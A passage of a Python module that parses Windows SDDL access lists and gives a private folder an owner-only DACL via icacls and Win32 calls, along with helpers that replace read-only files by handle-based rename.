    flags: frozenset[str]
    #: Its rights, such as ``FA`` for full control or a hex mask.
    rights: str
    #: The account or group, as a SID or an SDDL alias such as ``SY``.
    sid: str


class _SddlList(NamedTuple):
    """A folder's list as SDDL writes it, such as ``D:PAI(A;OICI;FA;;;SY)`` (`_read_sddl`)."""

    #: Its flags, such as ``PAI``: ``P`` is for a list protected from its parent's.
    flags: str
    #: Its entries, in order; None for one this doesn't read, such as one with a condition.
    entries: list[_SddlEntry | None]


def _read_sddl(sddl: str) -> _SddlList | None:
    """The list ``sddl`` holds, alone or as ``icacls /save`` writes it after the folder's name; None when it holds none it reads whole.

    The list is the line that starts with ``D:``: its flags, then its
    entries, up to the end of the line or an ``S:`` list. Each entry is split
    from the next by its parentheses, counting their depth, so an entry with
    a condition, which holds parentheses of its own, is one entry, read as
    None (`_SddlList.entries`), and so is a callback entry of any kind
    (`_SDDL_CALLBACK_KINDS`). Every entry after it is still read. None when
    no line starts with ``D:``, and when the list can't be read whole: an
    entry never closes, or something other than an ``S:`` list follows the
    entries. cowork's ``readSddlList`` reads a list the same way.
    """
    line = next((text for text in sddl.splitlines() if text.startswith("D:")), None)
    if line is None:
        return None
    flags = _SDDL_DACL_FLAGS.match(line, 2)
    assert flags is not None  # The pattern matches the empty string.
    at = flags.end()
    entries: list[_SddlEntry | None] = []
    while at < len(line) and line[at] == "(":
        depth = 0
        for end in range(at, len(line)):
            if line[end] == "(":
                depth += 1
            elif line[end] == ")":
                depth -= 1
                if depth == 0:
                    break
        else:
            return None
        entries.append(_sddl_entry(line[at : end + 1]))
        at = end + 1
    rest = line[at:]
    if rest and not rest.startswith("S:"):
        return None
    return _SddlList(flags=flags.group(0), entries=entries)


def _sddl_entry(text: str) -> _SddlEntry | None:
    """One entry of a list, such as ``(A;OICI;FA;;;SY)``; None for one with a condition, a callback entry, or one this can't read."""
    parts = _SDDL_ACE.fullmatch(text)
    if not parts:
        return None
    kind, flags, rights, sid = parts.groups()
    if kind in _SDDL_CALLBACK_KINDS:
        return None
    # Each SDDL ACE flag is two letters, so "CIOI" holds CI and OI, not IO.
    flag_set = frozenset(flags[i : i + 2] for i in range(0, len(flags), 2))
    return _SddlEntry(text=text, kind=kind, flags=flag_set, rights=rights, sid=sid)


def owner_only_sddl(*, current: str, user_sid: str) -> str:
    """The owner-only list, in SDDL, that replaces the folder list ``current`` whole.

    Each plain explicit deny entry (``D``) ``current`` holds stays, first,
    as Windows orders a list, wherever it sat, an entry with a condition
    before it included (`_read_sddl`): it only takes rights away. Then
    SYSTEM, Administrators and ``user_sid`` each get full control, which
    every file and folder below inherits (`_OWNER_ONLY_SDDL_GRANTEES`); a
    ``user_sid`` that is SYSTEM or Administrators (`_sddl_forms`) gets no
    second grant. Nothing else stays: no inherited entry, since the list is protected from
    its parent's, and no other allow entry, such as OWNER RIGHTS or a grant
    to another account, whoever added it. An entry with a condition goes,
    whether it allows or denies, and so does an object deny entry (``OD``):
    the list grants only SYSTEM, Administrators and the user, so dropping a
    deny entry only gives one of them more, never another account.
    `_sddl_is_owner_only` accepts the result. A ``current`` this can't read
    whole gives the three grants alone; `_apply_owner_only_acl` refuses such
    a list before it builds anything from it.
    """
    read = _read_sddl(current)
    denials = [
        entry.text
        for entry in (read.entries if read else [])
        if entry is not None and entry.kind == "D" and "ID" not in entry.flags
    ]
    # A process that runs as SYSTEM or as Administrators is granted already.
    user = [] if _sddl_forms(user_sid) & set(_OWNER_ONLY_SDDL_GRANTEES) else [user_sid]
    grants = [f"(A;OICI;FA;;;{sid})" for sid in (*_OWNER_ONLY_SDDL_GRANTEES, *user)]
    return "D:PAI" + "".join([*denials, *grants])


def icacls_restore_command(*, path: Path, saved: Path) -> list[str]:
    """The icacls call that sets ``path``'s list to the one the file ``saved`` holds, in one call.

    ``icacls /restore`` reads a file as ``icacls /save`` writes one: the
    folder's name in its parent, then its list in SDDL
    (`_apply_owner_only_acl`). ``/L`` sets a link's own list, never its
    target's.
    """
    return [_system_tool("icacls.exe"), str(path.parent), "/restore", str(saved), "/L", "/Q"]


def _sddl_is_owner_only(*, sddl: str, user_sid: str) -> bool:
    """Whether a folder's DACL, as SDDL, already is the owner-only list (`owner_only_sddl`).

    That is: inheritance is off (``D:P``), no entry is inherited (``ID``),
    SYSTEM, Administrators and the user each have full control that every
    entry below inherits, and no entry allows anything to any other account
    or group, OWNER RIGHTS (``OW``) included, whoever added it. A plain or
    object deny entry may name anyone, since it only takes rights away, and
    the apply drops the object one (`owner_only_sddl`). SDDL writes some SIDs
    by an alias, such as ``LS``, ``AU``, ``BU``, ``WD``, ``NS`` or ``OW``:
    only ``SY``, ``BA`` and the user's own forms (`_sddl_forms`) name one of
    the three, so any other alias counts as another account, and the apply
    that follows writes a list that holds none. An entry this can't read
    fails the check the same way, wherever it sits: an entry with a
    condition, such as ``XA``, ``ZA`` or ``XD``, which could hold for any
    account, and any other callback entry (`_read_sddl`). So does a list
    that can't be read whole.

    cowork's ``sddlIsOwnerOnly`` and cowork-server's ``sddl_is_owner_only``
    give the same answer for every row of the SDDL table in
    tests/test_workspace_private.py, and their own tests pin those rows.
    They differ on some lists no row holds, where this check fails and
    theirs may pass, for example a callback entry written without a
    condition, such as ``(XD;OICI;FA;;;WD)``, which they read by its kind,
    as a deny or as a grant to the account it names, a deny entry with an
    empty rights field, such as ``(D;OICI;;;;WD)``, and a list flag this
    check doesn't know, such as ``D:PX``. The apply here then writes the
    three grants alone (`owner_only_sddl`), and all three pass that list,
    so the applies don't alternate.
    """
    read = _read_sddl(sddl)
    if read is None or "P" not in read.flags:
        return False
    owners = ({"SY", "S-1-5-18"}, {"BA", "S-1-5-32-544"}, _sddl_forms(user_sid))
    granted: set[str] = set()
    for entry in read.entries:
        if entry is None or "ID" in entry.flags:
            return False
        if entry.kind in _SDDL_DENY_KINDS:
            continue
        if not any(entry.sid in forms for forms in owners):
            return False
        if entry.kind == "A" and entry.rights == "FA" and {"OI", "CI"} <= entry.flags and "IO" not in entry.flags:
            granted.add(entry.sid)
    return all(forms & granted for forms in owners)


#: SDDL's aliases for the accounts of this machine with RID 500, the
#: built-in Administrator, and 501, the built-in Guest.
_LOCAL_ACCOUNT_ALIASES = {"500": "LA", "501": "LG"}


def _sddl_forms(sid: str) -> set[str]:
    """The ways SDDL can write ``sid``.

    SYSTEM (``S-1-5-18``) is also ``SY``, and Administrators
    (``S-1-5-32-544``) ``BA``. An account of this machine with RID 500 is
    also ``LA``, and one with RID 501 ``LG``, as a CI runner's built-in
    Administrator shows: its SID is the machine's account-domain SID
    (`_machine_account_domain_sid`) plus that RID. A domain account with
    such a RID is not: ``LA`` and ``LG`` name only this machine's accounts.
    Where the machine's SID can't be read, ``LA`` and ``LG`` name no form of
    the user, so a grant to either counts as one to another account.
    """
    if sid == "S-1-5-18":
        return {sid, "SY"}
    if sid == "S-1-5-32-544":
        return {sid, "BA"}
    domain, _, rid = sid.rpartition("-")
    if sid.startswith("S-1-5-21-") and rid in _LOCAL_ACCOUNT_ALIASES and domain == _machine_account_domain_sid():
        return {sid, _LOCAL_ACCOUNT_ALIASES[rid]}
    return {sid}


#: SECURITY_MAX_SID_SIZE: the largest SID, in bytes.
_MAX_SID_BYTES = 68


@functools.lru_cache(maxsize=1)
def _machine_account_domain_sid() -> str | None:
    """This machine's account-domain SID, such as ``S-1-5-21-1-2-3``, or None when Windows can't say.

    The domain of the machine's own accounts carries the computer's name, so
    LookupAccountNameW on that name gives its SID. Read once per process.
    None off Windows.
    """
    try:
        win = _win32()
        ctypes = win.ctypes
        from ctypes import wintypes

        name = ctypes.create_unicode_buffer(256)
        size = wintypes.DWORD(len(name))
        if not win.kernel32.GetComputerNameW(name, ctypes.byref(size)):
            return None
        sid = ctypes.create_string_buffer(_MAX_SID_BYTES)
        sid_size = wintypes.DWORD(len(sid))
        domain = ctypes.create_unicode_buffer(256)
        domain_size = wintypes.DWORD(len(domain))
        use = wintypes.DWORD()
        found = win.advapi32.LookupAccountNameW(
            None, name.value, sid, ctypes.byref(sid_size), domain, ctypes.byref(domain_size), ctypes.byref(use)
        )
        if not found:
            return None
        return _sid_text(win=win, sid=ctypes.addressof(sid))
    except (AttributeError, OSError):
        return None


def _acl_is_owner_only(*, path: Path, user_sid: str) -> bool:
    """Whether the folder's own list is the owner-only one (`_read_own_list`).

    False whenever the list can't be read or parsed, so the caller applies it.
    """
    sddl = _read_own_list(path=path)
    return sddl is not None and _sddl_is_owner_only(sddl=sddl, user_sid=user_sid)


def _captured_acl(path: Path, raw: bytes) -> tuple[str, str] | None:
    """Require one complete record for the expected directory. Preserve an optional byte order mark."""
    try:
        name, current, end = raw.decode("utf-16-le").split("\r\n")
    except ValueError:
        return None
    if (
        name.removeprefix("\ufeff").casefold() != path.name.casefold()
        or end
        or current.splitlines() != [current]
        or _read_sddl(current) is None
    ):
        return None
    return name, current


def _read_own_list(*, path: Path) -> str | None:
    """Return the verified DACL captured for this directory."""
    with _list_file() as saved:
        raw = _save_own_list(path=path, saved=saved)
        record = _captured_acl(path, raw) if raw is not None else None
        return record[1] if record is not None else None


def _save_own_list(*, path: Path, saved: Path) -> bytes | None:
    """The folder's own list as ``icacls /save`` writes it to the file ``saved``; None when it can't be read.

    That is the folder's name, then its list in SDDL, in UTF-16. The save
    walks nothing, and ``/L`` reads a link's own list, never its target's.
    """
    try:
        result = _run_system_tool([_system_tool("icacls.exe"), str(path), "/save", str(saved), "/L", "/Q"])
        if result.returncode != 0 or not saved.is_file():
            return None
        return saved.read_bytes()
    except (OSError, subprocess.SubprocessError):
        return None


@contextmanager
def _list_file() -> Iterator[Path]:
    """A path for a file icacls saves a list to or restores one from, in a new folder of its own, both removed after.

    The folder is made in the user's profile, as the backends' import folder
    is (`anton.core.artifacts.backend_launcher`), never in the configured
    TEMP, which the environment chooses and which can sit where other
    accounts read or write: the file holds the list ``icacls /restore``
    sets, so another account that could change it would choose the
    folder's list.
    """
    saved = Path(tempfile.mkdtemp(prefix=".anton-acl-", dir=Path.home())) / "acl"
    try:
        yield saved
    finally:
        saved.unlink(missing_ok=True)
        saved.parent.rmdir()


#: GetVolumeInformationW's flag for a volume that stores access lists. NTFS
#: and ReFS set it; FAT, FAT32 and exFAT don't.
_FILE_PERSISTENT_ACLS = 0x00000008


def _volume_keeps_acls(*, path: Path) -> bool:
    """Whether the volume holding ``path`` stores access lists.

    True when Windows can't say, so an unknown volume still gets the list and
    still refuses when icacls fails.
    """
    try:
        import ctypes
        from ctypes import wintypes

        kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
        root = ctypes.create_unicode_buffer(32768)
        if not kernel32.GetVolumePathNameW(str(path), root, len(root)):
            return True
        flags = wintypes.DWORD()
        if not kernel32.GetVolumeInformationW(root, None, 0, None, None, ctypes.byref(flags), None, 0):
            return True
    except (AttributeError, OSError):
        return True
    return bool(flags.value & _FILE_PERSISTENT_ACLS)


def _set_directory_dacl(*, path: Path, st: os.stat_result, user_sid: str, sddl: str) -> None:
    """Set just the protected DACL as the directory owner, without a restore privilege."""
    from ctypes import wintypes

    win = _win32()
    ctypes = win.ctypes
    access = _READ_CONTROL | _WRITE_DAC | _FILE_READ_ATTRIBUTES
    flags = _FILE_FLAG_BACKUP_SEMANTICS | _FILE_FLAG_OPEN_REPARSE_POINT
    handle = win.kernel32.CreateFileW(str(_long_path(path)), access, _FILE_SHARE_ALL, None, _OPEN_EXISTING, flags, None)
    if handle in (None, ctypes.c_void_p(-1).value):
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        _require_handle_is_folder(win=win, handle=handle, folder=path, st=st, allow_cloud=True)
        if not _owner_is_accepted(owner_sid=_handle_owner_sid(win=win, handle=handle, path=path), user_sid=user_sid):
            raise _OwnedByAnotherAccount(path=path, shown=path, uid=None)
        descriptor = ctypes.c_void_p()
        if not win.advapi32.ConvertStringSecurityDescriptorToSecurityDescriptorW(sddl, 1, ctypes.byref(descriptor), None):
            raise ctypes.WinError(ctypes.get_last_error())
        try:
            present, defaulted = wintypes.BOOL(), wintypes.BOOL()
            dacl = ctypes.c_void_p()
            if not win.advapi32.GetSecurityDescriptorDacl(
                descriptor, ctypes.byref(present), ctypes.byref(dacl), ctypes.byref(defaulted)
            ):
                raise ctypes.WinError(ctypes.get_last_error())
            # A null DACL grants everyone full access.
            if not present.value or not dacl.value:
                raise _list_not_applied(path=path, why="the new list is missing")
            info = _DACL_SECURITY_INFORMATION | _PROTECTED_DACL_SECURITY_INFORMATION
            status = win.advapi32.SetSecurityInfo(handle, _SE_FILE_OBJECT, info, None, None, dacl, None)
            if status:
                raise ctypes.WinError(status)
        finally:
            win.kernel32.LocalFree(descriptor)
    finally:
        win.kernel32.CloseHandle(handle)


def _apply_owner_only_acl(*, path: Path, user_sid: str, st: os.stat_result) -> None:
    """Replace the folder's list whole with the owner-only one for ``user_sid`` (`owner_only_sddl`), or raise PrivateFolderRefused.

    ``icacls /save`` writes the folder's list to a file first, for the plain
    deny entries it keeps. A list that can't be read, or can't be read whole
    (`_read_sddl`), such as one whose entry never closes, refuses the
    folder, since the list that replaced it would drop them. Only the list
    in that file changes: the folder's name stays as icacls wrote it, byte
    for byte. One ``icacls /restore`` call then sets the new list from the
    file (`icacls_restore_command`), and Windows passes its grants to every
    file and folder below. The list is then read back: icacls can exit 0
    and leave a list as it was, so a list that still isn't owner-only, or
    that can't be read back, refuses the folder, and `_protect_windows_dir`,
    which removed the marker before the apply, leaves none. A grant placed
    on an entry below stays: this replaces only the folder's own list.
    `_protect_windows_dir` calls it only for a folder whose list isn't
    owner-only yet.
    """
    try:
        with _list_file() as saved:
            raw = _save_own_list(path=path, saved=saved)
            if raw is None:
                raise _list_not_applied(path=path, why="its current list could not be read")
            record = _captured_acl(path, raw)
            if record is None:
                raise _list_not_applied(path=path, why="its current list could not be read whole")
            name, current = record
            target = owner_only_sddl(current=current, user_sid=user_sid)
            restored = f"{name}\r\n{target}\r\n"
            saved.write_bytes(restored.encode("utf-16-le"))
            result = _run_system_tool(icacls_restore_command(path=path, saved=saved))
    except PrivateFolderRefused:
        raise
    except (OSError, subprocess.SubprocessError) as exc:
        raise _list_not_applied(path=path, why="icacls did not run") from exc
    if result.returncode == _ERROR_NOT_ALL_ASSIGNED:
        # A standard user may lack the privilege icacls requests for
        # /restore but have WRITE_DAC on the directory they just created.
        try:
            _set_directory_dacl(path=path, st=st, user_sid=user_sid, sddl=target)
        except PrivateFolderRefused:
            raise
        except OSError as exc:
            raise _list_not_applied(path=path, why="Windows could not set its list") from exc
    elif result.returncode:
        raise _list_not_applied(path=path, why=f"icacls exited with status {result.returncode}")
    # Read back by its own save, as `_acl_is_owner_only` reads it: icacls can
    # exit 0 for a list it didn't set.
    after = _read_own_list(path=path)
    if after is None:
        raise _list_not_applied(path=path, why="its list could not be read back")
    if not _sddl_is_owner_only(sddl=after, user_sid=user_sid):
        raise _list_not_applied(path=path, why="the folder's list did not change")


def _list_not_applied(*, path: Path, why: str) -> PrivateFolderRefused:
    """The refusal for a folder that couldn't take the owner-only list. cowork-server's ``_list_not_applied`` gives the same advice."""
    return PrivateFolderRefused(
        errno.EACCES,
        f"Could not give {path} an owner-only access list: {why}. "
        "Check that your account can change the folder's permissions, then try again",
        str(path),
    )


#: SetFileInformationByHandle's classes for FILE_BASIC_INFO and for
#: FILE_RENAME_INFO with flags, and the flags that replace the file at the new
#: name: replace it even while a handle is open to it (POSIX_SEMANTICS,
#: Windows 10 1607 and later), and replace it even when it is read-only
#: (IGNORE_READONLY_ATTRIBUTE, Windows 10 1809 and later). cowork-server's
#: ``_replace_by_handle`` uses the same classes and flags.
_FILE_BASIC_INFO = 0
_FILE_RENAME_INFO_EX = 22
_FILE_RENAME_FLAG_REPLACE_IF_EXISTS = 0x1
_FILE_RENAME_FLAG_POSIX_SEMANTICS = 0x2
_FILE_RENAME_FLAG_IGNORE_READONLY_ATTRIBUTE = 0x40
_FILE_WRITE_ATTRIBUTES = 0x0100
_FILE_ATTRIBUTE_READONLY = 0x1
_FILE_ATTRIBUTE_NORMAL = 0x80
_INVALID_FILE_ATTRIBUTES = 0xFFFFFFFF
#: The attributes FILE_BASIC_INFO may set on a file, as SetFileAttributes
#: may. cowork-server's ``_SETTABLE_ATTRIBUTES`` is the same set.
_SETTABLE_ATTRIBUTES = (
    stat.FILE_ATTRIBUTE_READONLY
    | stat.FILE_ATTRIBUTE_HIDDEN
    | stat.FILE_ATTRIBUTE_SYSTEM
    | stat.FILE_ATTRIBUTE_ARCHIVE
    | stat.FILE_ATTRIBUTE_TEMPORARY
    | stat.FILE_ATTRIBUTE_OFFLINE
    | stat.FILE_ATTRIBUTE_NOT_CONTENT_INDEXED
)


def _replace_on_windows(*, win: _Win32, source: Path, target: Path) -> None:
    """Move the file ``source`` over ``target``, as ``os.replace`` does, a read-only ``target`` included.

    ``os.replace`` refuses to replace a read-only file on Windows, while a
    rename on POSIX doesn't, so a read-only file with a second name couldn't
    be cut (`cut_extra_names`). The rename goes through the file's own handle
    with FileRenameInfoEx, which replaces the file at ``target`` even when it
    is read-only, and leaves the replaced file as it was, so its other names
    stay read-only. Where Windows doesn't take that flag, as before Windows
    10 1809, a read-only ``target`` is held open while it is replaced
    (`_replace_holding_the_old_file`), which keeps its other names read-only
    too. If neither rename is supported, only a file with one name can
    have its read-only attribute cleared by path. Refuse other files.
    """
    ctypes = win.ctypes
    handle = win.kernel32.CreateFileW(
        str(_long_path(source)), _DELETE, _FILE_SHARE_ALL, None, _OPEN_EXISTING, _FILE_FLAG_OPEN_REPARSE_POINT, None
    )
    if handle in (None, ctypes.c_void_p(-1).value):
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        flags = _FILE_RENAME_FLAG_REPLACE_IF_EXISTS | _FILE_RENAME_FLAG_IGNORE_READONLY_ATTRIBUTE
        if _rename_by_handle(win=win, handle=handle, target=target, flags=flags):
            return
        if _replace_holding_the_old_file(win=win, moved=handle, target=target):
            return
    finally:
        win.kernel32.CloseHandle(handle)
    _replace_clearing_read_only(win=win, source=source, target=target)


def _rename_by_handle(*, win: _Win32, handle: int, target: Path, flags: int) -> bool:
    """Rename the file open at ``handle`` to ``target`` with FileRenameInfoEx and ``flags``; False when Windows refuses."""
    ctypes = win.ctypes
    name = str(_long_path(target)).encode("utf-16-le")
    header = win.file_rename_information
    offset = header.FileName.offset
    # The head declares one character, so this leaves room for the closing
    # NUL, which create_string_buffer leaves zero.
    size = ctypes.sizeof(header) + len(name)
    buffer = ctypes.create_string_buffer(size)
    information = header.from_buffer(buffer)
    information.Flags = flags
    information.RootDirectory = None
    information.FileNameLength = len(name)
    ctypes.memmove(ctypes.addressof(buffer) + offset, name, len(name))
    return bool(win.kernel32.SetFileInformationByHandle(handle, _FILE_RENAME_INFO_EX, ctypes.byref(buffer), size))


def _replace_holding_the_old_file(*, win: _Win32, moved: int, target: Path) -> bool:
    """Rename the file open at ``moved`` over the read-only file at ``target``, holding the old file open.

    The old file's read-only attribute is cleared through a handle on it,
    the rename replaces the file while that handle is open (POSIX_SEMANTICS),
    and the attribute is set again through the handle, which still reaches
    the file's other names. cowork-server's ``_replace_holding_the_old_file``
    takes the same steps. False, with the old file as it was, when
    ``target`` is not read-only or can't be opened, or when Windows doesn't
    take the rename, as before Windows 10 1607 or on a share.
    """
    ctypes = win.ctypes
    replaced = win.kernel32.CreateFileW(
        str(_long_path(target)),
        _FILE_READ_ATTRIBUTES | _FILE_WRITE_ATTRIBUTES,
        _FILE_SHARE_ALL,
        None,
        _OPEN_EXISTING,
        _FILE_FLAG_OPEN_REPARSE_POINT,
        None,
    )
    if replaced in (None, ctypes.c_void_p(-1).value):
        return False
    try:
        information = win.file_information()
        if not win.kernel32.GetFileInformationByHandle(replaced, ctypes.byref(information)):
            return False
        attributes = information.dwFileAttributes & _SETTABLE_ATTRIBUTES
        if not attributes & _FILE_ATTRIBUTE_READONLY:
            return False
        if not _set_attributes_by_handle(win=win, handle=replaced, attributes=attributes & ~_FILE_ATTRIBUTE_READONLY):
            return False
        try:
            flags = _FILE_RENAME_FLAG_REPLACE_IF_EXISTS | _FILE_RENAME_FLAG_POSIX_SEMANTICS
            return _rename_by_handle(win=win, handle=moved, target=target, flags=flags)
        finally:
            # Always restore through the old handle, including when the rename failed.
            if not _set_attributes_by_handle(win=win, handle=replaced, attributes=attributes):
                raise ctypes.WinError(ctypes.get_last_error())
    finally:
        win.kernel32.CloseHandle(replaced)


def _set_attributes_by_handle(*, win: _Win32, handle: int, attributes: int) -> bool:
    """Set the attributes of the file open at ``handle``, leaving its times as they are; False when Windows refuses."""
    ctypes = win.ctypes
    # A time of 0 leaves it as it is. So would attributes of 0, which
    # FILE_ATTRIBUTE_NORMAL stands for.
    information = win.file_basic_information(FileAttributes=attributes or _FILE_ATTRIBUTE_NORMAL)
    return bool(
        win.kernel32.SetFileInformationByHandle(
            handle, _FILE_BASIC_INFO, ctypes.byref(information), ctypes.sizeof(information)
        )
    )


def _replace_clearing_read_only(*, win: _Win32, source: Path, target: Path) -> None:
    """``os.replace(source, target)`` with ``target``'s read-only attribute cleared first, and put back when it fails."""
    ctypes = win.ctypes
    opened = str(_long_path(target))
    attributes = win.kernel32.GetFileAttributesW(opened)
    read_only = attributes != _INVALID_FILE_ATTRIBUTES and attributes & _FILE_ATTRIBUTE_READONLY
    if read_only:
        st = os.lstat(opened)
        if st.st_nlink != 1 or not stat.S_ISREG(st.st_mode) or _is_name_surrogate(st):
            raise PermissionError(errno.EACCES, "Cannot preserve read-only attributes of another name", opened)
        cleared = attributes & ~_FILE_ATTRIBUTE_READONLY or _FILE_ATTRIBUTE_NORMAL
        if not win.kernel32.SetFileAttributesW(opened, cleared):
            raise ctypes.WinError(ctypes.get_last_error())
    try:
        os.replace(_long_path(source), _long_path(target))
    except OSError:
        if read_only:
            win.kernel32.SetFileAttributesW(opened, attributes)
        raise
